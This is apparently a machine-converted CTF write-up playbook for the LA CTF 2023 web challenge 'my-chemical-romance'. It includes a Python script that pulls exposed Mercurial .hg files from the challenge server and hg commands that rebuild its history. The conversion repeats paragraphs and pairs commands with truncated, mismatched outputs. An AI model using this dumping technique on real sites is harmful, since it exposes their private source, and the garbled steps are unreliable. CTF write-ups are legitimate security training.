---
id: challenge-my-chemical-romance-8de233
name: my-chemical-romance
description: Overall difficulty for me (From 1-10 stars): ★★★★★★★★★☆ 104 solves / 439 points
category: web
triggers: [my-chemical-romance, xss, la ctf 2023]
tools: [curl, wget, python, file, git]
artifacts: [.txt]
requires: [target]
auto: false
trusted: false
priority: 30
network: true
validation: imported
source_playbook: siunam321-ctf-writeups-12f1b3d0b1ad
source_type: challenge
version: 1.0.0
level: technique
depends_on: [web-category-overview]
references: [skill:web-category-overview]
created_at: 2026-12-20
updated_at: 2026-12-20
evaluation_status: unverified
---
# my-chemical-romance

> Converted from a challenge write-up. **Reference only:** this is
> challenge-specific evidence, not a reusable technique. Keep
> `auto: false` and `trusted: false` unless a generic technique is
> extracted and separately tested.

**Source:** `siunam321-ctf-writeups-12f1b3d0b1ad.json` (`TECH-06F6EBE8B000489B`)
**Source validation:** `imported`

## When to use

- my-chemical-romance
- xss
- LA CTF 2023

## Steps

### 1. Enumeration

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|16:27:08(HKT)]
└> hg clone https://my-chemical-romance.lac.tf/
abort: empty destination path is not valid
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)] └> curl -I https://my-chemical-romance.lac.tf/ HTTP/1.1 200 OK Server: nginx/1.23.2 Date: Sat, 11 Feb 2023 06:48:13 GMT Content-Type: text/html; charset=utf-8 Content-Length: 1976 Connection: keep-alive Content-Disposition: inline; filename=index.html Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT Cache-Control: no-cache ETag: "1676071552.0-1976-1075513058" Source-Control-Management-Type: Mercurial-SCM ... ┌[siu

### 2. Enumeration (command 2)

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```python
#!/usr/bin/env python3

import requests
from threading import Thread
from time import sleep
import os

def download(URL, file):
    requestResult = requests.get(URL + file)

    if 'Error 404: Page Not Found' not in requestResult.text:
        print(f'[+] Found valid file: {file}')
        
        with open(file, 'wb') as fd:
            fd.write(requestResult.text.encode('utf-8'))

def main():
    listFiles = [
        '.hg/00changelog.i',
        '.hg/branch',
        '.hg/cache/branch2-served',
        '.hg/cache/branchheads-served',
        '.hg/cache/checkisexec',
        '.hg/cache/checklink',
        '.hg/cache/checklink-target',
        '.hg/cache/checknoexec',
        '.hg/dirstate',
        '.hg/hgrc',
        '.hg/last-message.txt',
        '.hg/requires',
        '.hg/store',
        '.hg/store/00changelog.i',
        '.hg/store/00manifest.i',
        '.hg/store/fncache',
        '.hg/store/phaseroots',
        '.hg/store/undo',
        '.hg/store/undo.phaseroots',
        '.hg/store/requires',
        '.hg/undo.bookmarks',
        '.hg/undo.branch',
        '.hg/undo.desc',
        '.hg/undo.dirstate',
        '.hgignore'
    ]

    URL = 'https://my-chemical-romance.lac.tf/'

    if not os.path.exists('.hg'):
        os.makedirs('.hg')
        os.makedirs('.hg/cache')
        os.makedirs('.hg/store')
        os.makedirs('.hg/wcache')

    for file in listFiles:
        thread = Thread(target=download, args=(URL, file))
        thread.start()
        sleep(0.1)

if __name__ == '__main__':
    main()
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)] └> curl -I https://my-chemical-romance.lac.tf/ HTTP/1.1 200 OK Server: nginx/1.23.2 Date: Sat, 11 Feb 2023 06:48:13 GMT Content-Type: text/html; charset=utf-8 Content-Length: 1976 Connection: keep-alive Content-Disposition: inline; filename=index.html Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT Cache-Control: no-cache ETag: "1676071552.0-1976-1075513058" Source-Control-Management-Type: Mercurial-SCM ... ┌[siu

### 3. Enumeration (command 3)

Home page: A "My Chemical Romance" fanpage, cool. In here, we see 5 "My Chemical Romance"'s YouTube music video. Hmm... It seems empty. What if I go to a non-existence page? A custom 404 page? However, our supplied path did NOT reflected to the page. So, no XSS, CSTI/SSTI or other client-side vulnerability in here. After fumbling around, I found that the web application accept HEAD method: Wait. "Source-Control-Management-Type: Mercurial-SCM"?? I never heard this before. Let's google that: Hmm..

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|17:50:58(HKT)]
└> cat .hg/last-message.txt
Decided to keep my favorite song a secret :D
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.11|14:47:01(HKT)] └> curl -I https://my-chemical-romance.lac.tf/ HTTP/1.1 200 OK Server: nginx/1.23.2 Date: Sat, 11 Feb 2023 06:48:13 GMT Content-Type: text/html; charset=utf-8 Content-Length: 1976 Connection: keep-alive Content-Disposition: inline; filename=index.html Last-Modified: Fri, 10 Feb 2023 23:25:52 GMT Cache-Control: no-cache ETag: "1676071552.0-1976-1075513058" Source-Control-Management-Type: Mercurial-SCM ... ┌[siu

### 4. After the CTF

Now, this is a really weird quirk in Mercurial SCM. From this challenge's author -- bliutech: So the file we had to look for was .hg/store/data/gerardway2001.py.i! That way, we can finally checkout to the first commit: We found the flag! After the CTF has finished, I also reviewed my hg clone error output:* Wait... "empty destination path"??? Did I just miss that for the entire CTF?!! Umm... Gosh darn it! Anyway, we should able to get the flag by using checkout: We found the flag! Flag: <REDACTED_FLAG>

```bash
┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance)-[2023.02.12|16:27:08(HKT)]
└> hg clone https://my-chemical-romance.lac.tf/
abort: empty destination path is not valid
```

**Expected:** ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance/.hg/store/data)-[2023.02.13|17:17:44(HKT)] └> wget https://my-chemical-romance.lac.tf/.hg/store/data/gerard__way2001.py.i [...] ... ┌[siunam♥earth]-(~/ctf/LA-CTF-2023/Web/my-chemical-romance/.hg/store/data)-[2023.02.13|17:22:21(HKT)] └> hg checkout 2445227b04cd file 'gerard_way2001.py' was deleted in local [working copy] but was modified in other [destination]. You can use (c)hanged version, leave (d)eleted, or leave (u)nresolved. What d

## Placeholders to review

`HKT`

## Review checklist

- Replace challenge-specific paths, hostnames, hashes, and constants.
- Confirm the command works on a synthetic fixture.
- Set `auto: true` and `trusted: true` only after a successful test.
- Do not store live flags or credentials in this skill.
